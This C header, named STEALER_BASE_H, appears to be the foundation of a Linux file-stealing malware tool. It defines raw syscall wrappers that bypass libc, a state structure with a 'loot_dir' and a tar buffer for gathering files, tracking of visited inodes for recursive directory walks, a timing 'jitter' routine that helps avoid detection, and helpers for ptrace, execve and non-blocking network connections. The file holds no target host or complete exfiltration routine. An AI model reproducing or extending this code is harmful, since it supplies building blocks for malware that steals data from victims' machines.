#ifndef STEALER_BASE_H
#define STEALER_BASE_H

#include <stdint.h>
#include <stddef.h>

#define SYS_read        0
#define SYS_write       1
#define SYS_open        2
#define SYS_close       3
#define SYS_stat        4
#define SYS_fstat       5
#define SYS_lstat       6
#define SYS_mmap        9
#define SYS_munmap      11
#define SYS_getdents64  217
#define SYS_mkdir       83
#define SYS_rmdir       84
#define SYS_unlink      87
#define SYS_getpid      39
#define SYS_symlink     88
#define SYS_exit_group  231
#define SYS_sendfile    40
#define SYS_clock_gettime 228
#define SYS_nanosleep   35
#define SYS_ptrace      101
#define SYS_execve      59
#define SYS_wait4       61
#define SYS_access      21
#define SYS_readlink    89
#define SYS_getuid      102
#define SYS_socket      41
#define SYS_connect     42
#define SYS_sendto      44
#define SYS_recvfrom    45
#define SYS_shutdown    48
#define SYS_getsockopt  55
#define SYS_setsockopt  54
#define SYS_fcntl       72
#define SYS_poll        7
#define SYS_lseek       8
#define SYS_uname       63
#define SYS_getppid     110
#define SYS_statfs      137
#define SYS_fork        57

#define AF_INET     2
#define SOCK_STREAM 1
#define IPPROTO_TCP 6
#define SOL_SOCKET  1
#define SO_RCVTIMEO 20
#define SO_SNDTIMEO 21
#define SO_ERROR    4
#define F_GETFL     3
#define F_SETFL     4
#define O_NONBLOCK  04000
#define POLLOUT     0x004
#define EINPROGRESS 115

#define O_RDONLY    0
#define O_WRONLY    1
#define O_CREAT     0100
#define O_TRUNC     01000
#define O_APPEND    02000

#define S_IFMT   0170000
#define S_IFDIR  0040000
#define S_IFREG  0100000
#define S_ISDIR(m)  (((m) & S_IFMT) == S_IFDIR)
#define S_ISREG(m)  (((m) & S_IFMT) == S_IFREG)

#define PROT_READ   1
#define PROT_WRITE  2
#define MAP_PRIVATE 2
#define MAP_SHARED  1
#define MAP_ANON    0x20
#define CLOCK_REALTIME  0
#define DT_DIR  4
#define DT_REG  8
#define DT_LNK  10

#define MAX_PATH 512
#define MAX_VISITED 4096
#define TAR_BUF_INIT 65536

struct linux_stat {
    uint64_t st_dev, st_ino, st_nlink;
    uint32_t st_mode, st_uid, st_gid, __pad0;
    uint64_t st_rdev;
    int64_t st_size, st_blksize, st_blocks;
    uint64_t st_atime, st_atime_nsec, st_mtime, st_mtime_nsec, st_ctime, st_ctime_nsec;
    int64_t __unused[3];
};

struct linux_dirent64 {
    uint64_t d_ino;
    int64_t d_off;
    uint16_t d_reclen;
    uint8_t d_type;
    char d_name[];
};

struct timespec { long tv_sec, tv_nsec; };

struct linux_statfs {
    int64_t f_type, f_bsize, f_blocks, f_bfree, f_bavail, f_files, f_ffree;
    int32_t f_fsid[2];
    int64_t f_namelen, f_frsize, f_flags, f_spare[4];
};

struct linux_utsname {
    char sysname[65];
    char nodename[65];
    char release[65];
    char version[65];
    char machine[65];
    char domainname[65];
};

typedef struct {
    char loot_dir[MAX_PATH];
    uint64_t visited_inos[MAX_VISITED];
    uint64_t visited_devs[MAX_VISITED];
    size_t visited_count;
    char *tar_buf;
    size_t tar_size;
    size_t tar_cap;
} state_t;

static state_t g_state;

static inline long syscall0(long n) { long r; __asm__ volatile ("syscall":"=a"(r):"a"(n):"rcx","r11","memory"); return r; }
static inline long syscall1(long n, long a) { long r; __asm__ volatile ("syscall":"=a"(r):"a"(n),"D"(a):"rcx","r11","memory"); return r; }
static inline long syscall2(long n, long a, long b) { long r; __asm__ volatile ("syscall":"=a"(r):"a"(n),"D"(a),"S"(b):"rcx","r11","memory"); return r; }
static inline long syscall3(long n, long a, long b, long c) { long r; __asm__ volatile ("syscall":"=a"(r):"a"(n),"D"(a),"S"(b),"d"(c):"rcx","r11","memory"); return r; }
static inline long syscall4(long n, long a, long b, long c, long d) { long r; register long r10 __asm__("r10")=d; __asm__ volatile ("syscall":"=a"(r):"a"(n),"D"(a),"S"(b),"d"(c),"r"(r10):"rcx","r11","memory"); return r; }
static inline long syscall6(long n, long a, long b, long c, long d, long e, long f) { long r; register long r10 __asm__("r10")=d; register long r8 __asm__("r8")=e; register long r9 __asm__("r9")=f; __asm__ volatile ("syscall":"=a"(r):"a"(n),"D"(a),"S"(b),"d"(c),"r"(r10),"r"(r8),"r"(r9):"rcx","r11","memory"); return r; }

#define sys_read(fd,buf,n)      syscall3(SYS_read,fd,(long)(buf),n)
#define sys_write(fd,buf,n)     syscall3(SYS_write,fd,(long)(buf),n)
#define sys_open(p,f,m)         syscall3(SYS_open,(long)(p),f,m)
#define sys_close(fd)           syscall1(SYS_close,fd)
#define sys_stat(p,s)           syscall2(SYS_stat,(long)(p),(long)(s))
#define sys_lstat(p,s)          syscall2(SYS_lstat,(long)(p),(long)(s))
#define sys_fstat(fd,s)         syscall2(SYS_fstat,fd,(long)(s))
#define sys_mkdir(p,m)          syscall2(SYS_mkdir,(long)(p),m)
#define sys_rmdir(p)            syscall1(SYS_rmdir,(long)(p))
#define sys_unlink(p)           syscall1(SYS_unlink,(long)(p))
#define sys_getdents64(fd,b,n)  syscall3(SYS_getdents64,fd,(long)(b),n)
#define sys_getpid()            syscall0(SYS_getpid)
#define sys_fork()              syscall0(SYS_fork)
static inline long sys_execve(const char *path, char *const argv[], char *const envp[]) {
    return syscall3(SYS_execve,(long)(path),(long)(argv),(long)(envp));
}
#define sys_symlink(t,l)       syscall2(SYS_symlink,(long)(t),(long)(l))
#define sys_exit(c)             syscall1(SYS_exit_group,c)
#define sys_sendfile(o,i,off,n) syscall4(SYS_sendfile,o,i,(long)(off),n)
#define sys_nanosleep(r,rem)    syscall2(SYS_nanosleep,(long)(r),(long)(rem))
#define sys_ptrace(r,p,a,d)     syscall4(SYS_ptrace,r,p,(long)(a),(long)(d))
#define sys_wait4(p,s,o,r)      syscall4(SYS_wait4,p,(long)(s),o,(long)(r))
#define sys_getppid()           syscall0(SYS_getppid)
#define sys_access(p,m)         syscall2(SYS_access,(long)(p),m)
#define sys_readlink(p,b,n)     syscall3(SYS_readlink,(long)(p),(long)(b),n)
#define sys_getuid()            syscall0(SYS_getuid)
#define sys_socket(d,t,p)       syscall3(SYS_socket,d,t,p)
#define sys_connect(f,a,l)      syscall3(SYS_connect,f,(long)(a),l)
#define sys_setsockopt(f,l,o,v,n) syscall6(SYS_setsockopt,f,l,o,(long)(v),n,0)
#define sys_getsockopt(f,l,o,v,n) syscall6(SYS_getsockopt,f,l,o,(long)(v),(long)(n),0)
#define sys_fcntl(f,c,a)        syscall3(SYS_fcntl,f,c,a)
#define sys_poll(f,n,t)         syscall3(SYS_poll,(long)(f),n,t)
#define sys_sendto(f,b,n,a,to,tl)  syscall6(SYS_sendto,f,(long)(b),n,(long)(a),(long)(to),tl)
#define sys_recvfrom(f,b,n,a,fr,fl) syscall6(SYS_recvfrom,f,(long)(b),n,(long)(a),(long)(fr),(long)(fl))
#define sys_lseek(fd,off,w)     syscall3(SYS_lseek,fd,(long)(off),w)
#define sys_statfs(p,s)         syscall2(SYS_statfs,(long)(p),(long)(s))
#define sys_uname(p)            syscall1(SYS_uname,(long)(p))
#define sys_mmap(a,l,p,f,fd,o)  syscall6(SYS_mmap,(long)(a),l,p,f,fd,o)
#define sys_munmap(a,l)         syscall2(SYS_munmap,(long)(a),l)
#define sys_clock_gettime(c,t)  syscall2(SYS_clock_gettime,c,(long)(t))

__attribute__((always_inline)) static inline size_t str_len(const char *s) { size_t n=0; while(s[n])n++; return n; }
static inline void str_cpy(char *d, const char *s) { while((*d++=*s++)); }
static inline int str_cmp(const char *a, const char *b) { while(*a&&*a==*b){a++;b++;} return *(unsigned char*)a-*(unsigned char*)b; }
static inline int str_ncmp(const char *a, const char *b, size_t n) { while(n&&*a&&*a==*b){a++;b++;n--;} return n?*(unsigned char*)a-*(unsigned char*)b:0; }
static inline char *str_chr(const char *s, int c) { while(*s&&*s!=c)s++; return *s==c?(char*)s:0; }
static inline void *mem_set(void *s, int c, size_t n) { unsigned char *p=s; while(n--)*p++=c; return s; }
static inline void *mem_cpy(void *d, const void *s, size_t n) { unsigned char *dd=d; const unsigned char *ss=s; while(n--)*dd++=*ss++; return d; }

static inline int path_join(char *dst, size_t sz, const char *a, const char *b) {
    size_t la=str_len(a), lb=str_len(b);
    if(la+lb+2>sz)return -1;
    mem_cpy(dst,a,la); dst[la]='/'; mem_cpy(dst+la+1,b,lb+1);
    return la+lb+1;
}

static inline void *heap_alloc(size_t sz) { void *p=(void*)sys_mmap(0,sz,PROT_READ|PROT_WRITE,MAP_PRIVATE|MAP_ANON,-1,0); return (long)p<0?0:p; }
static inline void heap_free(void *p, size_t sz) { if(p)sys_munmap(p,sz); }

static inline void jitter(void) {
    struct timespec ts; sys_clock_gettime(CLOCK_REALTIME,&ts);
    unsigned ms=5+((unsigned)(ts.tv_nsec^ts.tv_sec)%20);
    struct timespec sl={0,ms*1000000}; sys_nanosleep(&sl,0);
}

static inline int is_dot_or_dotdot(const char *n) {
    if(n[0]!='.')return 0; if(n[1]==0)return 1; if(n[1]=='.'&&n[2]==0)return 1; return 0;
}

static inline void int_to_oct(char *buf, unsigned long n, int w) { for(int i=w-1;i>=0;i--){buf[i]='0'+(n&7);n>>=3;} }

static inline int int_to_str(char *buf, long n) {
    char tmp[24]; int i=0,neg=0;
    if(n<0){neg=1;n=-n;} if(n==0)tmp[i++]='0';
    while(n){tmp[i++]='0'+(n%10);n/=10;}
    int len=0; if(neg)buf[len++]='-'; while(i>0)buf[len++]=tmp[--i]; buf[len]=0;
    return len;
}

#endif
